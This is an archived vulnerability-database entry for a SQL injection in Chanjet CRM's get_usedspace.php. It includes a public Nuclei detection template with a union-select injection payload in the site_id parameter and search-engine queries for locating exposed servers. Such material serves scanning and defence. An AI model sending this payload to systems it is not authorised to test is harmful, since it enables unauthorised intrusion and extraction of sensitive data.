---
title: 'chanjet-crm-sqli: Chanjet CRM - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: chanjet
product: Chanjet CRM
published: '2026-04-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/chanjet-tplus/chanjet-crm-sqli.yaml
biupoc_url: https://poc.biu.life/ti/1OJsqMflTZfWScn6ACqN92bUHbdnw8nm-Tlfb-nzl3wfs2ufuosb_RWWpquINbvHcsvZHYw70oqhJ0Z6L_VL
references:
- https://www.sentinelone.com/vulnerability-database/cve-2025-14189/
- https://nvd.nist.gov/vuln/detail/CVE-2025-13788
- https://vuldb.com/?submit.690084
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/chanjet-tplus/chanjet-crm-sqli.yaml
- https://nvd.nist.gov/vuln/detail/cve-2025-5152
- https://www.cve.org/CVERecord?id=CVE-2025-14189
- https://pentest-tools.com/vulnerabilities-exploits/chanjet-crm-sql-injection_29163
- https://radar.offseq.com/threat/cve-2025-7915-sql-injection-in-chanjet-crm-f0d58d03
- https://s4e.io/tools/chanjet-crm-sqli-scanner
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/chanjet-CRM-sqli.yaml
---

# chanjet-crm-sqli: Chanjet CRM - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/1OJsqMflTZfWScn6ACqN92bUHbdnw8nm-Tlfb-nzl3wfs2ufuosb_RWWpquINbvHcsvZHYw70oqhJ0Z6L_VL) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Chanjet CRM
- **收录日期**：2026-04-09
- **PoC 状态**：Public

## 描述

SQL injection exists in the Chanjet CRM get_usedspace.php, and sensitive information can be obtained through the vulnerability.

## PoC

```yaml
id: chanjet-crm-sqli

info:
  name: Chanjet CRM - SQL Injection
  author: luckying1314@139.com
  severity: high
  description: |
    SQL injection exists in the Chanjet CRM get_usedspace.php, and sensitive information can be obtained through the vulnerability.
  reference:
    - https://www.chanjet.com/
  classification:
    cwe-id: CWE-89
  metadata:
    max-request: 1
    vendor: chanjet
    product: chanjet CRM
    fofa-query: 'title="畅捷CRM"'
    shodan-query: 'title:"畅捷CRM"'
  tags: sqli,chanjet,crm

variables:
  num: '999999999'

http:
  - method: GET
    path:
      - "{{BaseURL}}/webservice/get_usedspace.php?site_id=-1%20and%201=2%20union%20all%20select%20(md5({{num}}))"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '<result>{{md5(num)}}'

      - type: status
        status:
          - 200
# digest: 490a00463044022022d6c0fe00ade1cc5df45236ba21710cc9201f94165fe9f505aa79604342f81302205cb5cc7ae5dc0b53ddfb38a2f72eadb598d97471c9103c63ea9fef965e3b795b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_chanjet-crm-sqli-chanjet-crm-sql-injection.yaml`](../../pocs/2026/2026_chanjet-crm-sqli-chanjet-crm-sql-injection.yaml)


## 参考链接

- https://www.sentinelone.com/vulnerability-database/cve-2025-14189/
- https://nvd.nist.gov/vuln/detail/CVE-2025-13788
- https://vuldb.com/?submit.690084
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/chanjet-tplus/chanjet-crm-sqli.yaml
- https://nvd.nist.gov/vuln/detail/cve-2025-5152
- https://www.cve.org/CVERecord?id=CVE-2025-14189
- https://pentest-tools.com/vulnerabilities-exploits/chanjet-crm-sql-injection_29163
- https://radar.offseq.com/threat/cve-2025-7915-sql-injection-in-chanjet-crm-f0d58d03
- https://s4e.io/tools/chanjet-crm-sqli-scanner
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/chanjet-CRM-sqli.yaml
